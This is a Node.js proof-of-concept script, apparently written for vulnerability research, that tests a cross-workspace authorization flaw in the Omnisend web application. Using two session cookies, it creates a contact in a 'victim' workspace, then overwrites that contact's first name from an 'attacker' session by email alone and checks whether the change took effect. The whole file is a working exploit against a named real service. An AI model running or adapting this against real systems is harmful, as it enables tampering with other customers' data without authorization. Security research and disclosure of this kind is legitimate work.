const fs = require('fs');

const C1 = fs.readFileSync('cookie1.txt', 'utf8');
const C2 = fs.readFileSync('cookie2.txt', 'utf8');
const E = 'x' + Date.now().toString(36) + '@example.com';

const call = async (cookie, method, path, body) => {
  const r = await fetch('https://app.omnisend.com' + path, {
    method,
    headers: { cookie, 'content-type': 'application/json', accept: 'application/json' },
    body: body ? JSON.stringify(body) : undefined,
  });
  let t = '';
  try { t = (await r.text()).slice(0, 200); } catch (_) {}
  return { s: r.status, t };
};

(async () => {
  console.log('email', E);

  // 1. create the contact inside the VICTIM workspace only
  const made = await call(C2, 'POST', '/REST/oneByOne/v1/add', { email: E, firstName: 'original' });
  console.log('1 create (owner):', made.s, made.t);
  const id = (made.t.match(/"contactID":"([^"]+)"/) || [])[1];
  console.log('   victim contactID:', id);

  // 2. attacker confirms it is not visible to them
  let list = await call(C1, 'GET', '/REST/contacts/v2/contacts');
  console.log('2 attacker sees it before write:', list.t.includes(E));

  // 3. attacker writes by email, no contactID at all
  const w = await call(C1, 'PUT', '/REST/oneByOne/v1/update', { email: E, firstName: 'WRITTEN-BY-ATTACKER' });
  console.log('3 attacker PUT:', w.s, w.t);

  // 4. owner reads the contact back
  const back = await call(C2, 'GET', '/REST/contacts/v1/contacts/' + id);
  const hit = back.t.includes('WRITTEN-BY-ATTACKER');
  console.log('4 owner reads:', back.s, back.t.slice(0, 180));
  console.log('   >>> field changed on victim side:', hit);
  fs.writeFileSync('finding.json', JSON.stringify({ email: E, id, changed: hit }, null, 1));
})();
